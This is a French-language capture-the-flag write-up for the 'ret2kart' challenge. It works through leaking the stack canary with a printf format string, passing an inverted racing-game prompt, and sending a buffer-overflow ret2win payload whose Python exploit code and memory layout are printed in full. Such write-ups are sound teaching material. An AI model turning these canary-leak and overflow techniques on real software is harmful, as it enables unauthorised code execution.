# Write-up — ret2kart

> Solution complète. À ne lire qu'après avoir essayé.

## 0. TL;DR

```sh
make -C src
python3 solve/exploit.py --local --verbose
# [*] win      = 0x401770
# [*] kart_ret = 0x401898
# [*] scanning %6$p .. %80$p
# [+] flag (canary slot %11$p): GCDxGLORY{c4n4ry_l34k_t0_r3t2w1n}
```

Chaîne : `b"A"*0x20 + p64(canary) + p64(0) + p64(kart_ret) + p64(win)`.

(Les adresses ci-dessus sont celles de la build gcc de référence ; elles
bougent selon le compilateur, l'exploit les résout via `nm`.)

## 1. Reconnaissance

```console
$ file src/ret2kart
ELF 64-bit LSB executable, x86-64, ... dynamically linked, not stripped
$ checksec --file=src/ret2kart
RELRO: Full   CANARY: yes   NX: yes   PIE: No PIE
$ nm -n src/ret2kart | grep -E ' win$| kart_ret$'
0000000000401770 T win
0000000000401898 T kart_ret
```

`Type: EXEC` → non-PIE, adresses fixes. `win()` n'est appelée nulle part :
c'est la cible du ret2win. CET est désactivé (`-fcf-protection=none`), donc
un `ret` vers `win` est autorisé.

## 2. Format string (fuite du canary)

Le power-up `4` lit un nom puis fait `printf(name)` :

```
> 4
[!] Enter name for your Power-Up: %11$p
[!] You start the race with: 0x....00
```

On scanne les slots et on garde celui qui ressemble à un canary glibc :

```python
value & 0xFF == 0          # octet de poids faible NUL
value >> 48 != 0           # pas un pointeur 0x00007f...
value >= 0x1000000000000   # assez grand
```

Sur la build gcc de référence, c'est `%11$p`. Le slot dépend du compilateur
(disposition de la frame de `custom()`) : **l'exploit ne le suppose pas, il
le découvre** en scannant de `%6$p` à `%80$p`.

## 3. Flux de jeu — le piège des virages

Sept tours s'affichent :

```
[!] Warning! RIGHT turn ahead:
```

Dans `main.c` :

```c
const char *turns[2] = {"LEFT", "RIGHT"};
int  left     = rand() & 1;
char expected = left ? 'L' : 'R';          // left=1 -> attend 'L'
printf("... %s turn ahead: ", turns[left]); // left=1 -> affiche "RIGHT"
```

→ la réponse attendue est **l'inverse** du mot affiché : « RIGHT » → `L`,
« LEFT » → `R`. Répondre la lettre littérale fait perdre la course au premier
virage (c'est l'erreur classique sur ce challenge). Puis :

```
[!] You are second! Take the shortcut? (y/n)   -> y
[*] Please tell us a few things about your race:
```

## 4. Le débordement (vuln.S)

```
buf        rbp-0x28
canary     rbp-0x08   (+0x20 depuis buf)
saved rbp  rbp+0x00   (+0x28)
return     rbp+0x08   (+0x30)
```

`vulnerable_read()` fait `read(0, buf, 0x88)` dans un buffer de `0x20`.
Payload :

```
0x00  "A"*0x20
0x20  p64(canary)      # on remet le canary intact -> pas de __stack_chk_fail
0x28  p64(0)           # saved rbp (inutilisé)
0x30  p64(kart_ret)    # adresse de retour -> gadget d'alignement
0x38  p64(win)
```

`kart_ret` (un `ret` nu) réaligne `rsp` : après le `ret` de
`vulnerable_read`, `rsp % 16 == 0`, or `win` attend `8` à l'entrée ; sans le
gadget un `movaps` dans `win` lèverait `SIGSEGV`.

## 5. Même connexion obligatoire

```
socat TCP-LISTEN:1337,reuseaddr,fork EXEC:/app/run.sh
```

`fork`+`exec` = un process par connexion, et le canary glibc est tiré de
`AT_RANDOM` au démarrage → il diffère d'une connexion à l'autre. Donc fuite,
course et payload doivent se faire sur **la même socket**. Le scan préalable
n'ouvre que des connexions jetables pour **identifier** le slot ; l'attaque
réelle re-fuit le canary sur la connexion qui enverra le payload.

## 6. Cœur de l'exploit

```python
tube.recvuntil(b"> ");            tube.sendall(b"4\n")
tube.recvuntil(b"Power-Up: ");    tube.sendall(f"%{slot}$p\n".encode())
tube.recvuntil(b"with: ")
canary = int(re.search(rb"0x[0-9a-f]+", tube.recvline()).group(), 16)

for _ in range(7):
    seg = tube.recvuntil(b"turn ahead: ").rsplit(b"Warning!", 1)[-1]
    tube.sendall((b"R" if b"LEFT" in seg else b"L") + b"\n")   # INVERSE
    tube.recvuntil(b"Nice!")

tube.recvuntil(b"(y/n) "); tube.sendall(b"y\n")
tube.recvuntil(b"race: ")
tube.sendall(b"A"*0x20 + p64(canary) + p64(0) + p64(kart_ret) + p64(win))
print(tube.recv_all())
```

`win`/`kart_ret` sont résolus via `nm` sur le binaire (`solve/exploit.py`),
donc rien n'est codé en dur.

## 7. Comparaison avec la référence (Super Jumpio Kart)

| Étape | Super Jumpio Kart | ret2kart |
| --- | --- | --- |
| Fuite canary | `%9$p` | `%N$p`, N découvert |
| Fuite libc / PIE | nécessaire | inutile |
| Cible | `system("/bin/sh")` | `win()` |
| Chaîne | `pop rdi; ret` + `/bin/sh` | `kart_ret` + `win` |
| Alignement | `ret` de la libc | gadget `kart_ret` du binaire |

## 8. Dépannage

* `*** stack smashing detected ***` → canary faux : fuite et payload pas sur
  la même connexion.
* `SIGSEGV` dans `win` → `kart_ret` oublié (alignement).
* Course perdue au 1er virage → virages **non inversés**.
* Pas de flag en local → `win()` lit `flag.txt` dans le cwd ; l'exploit
  `--local` lance le binaire depuis `deploy/` (où se trouve `flag.txt`).
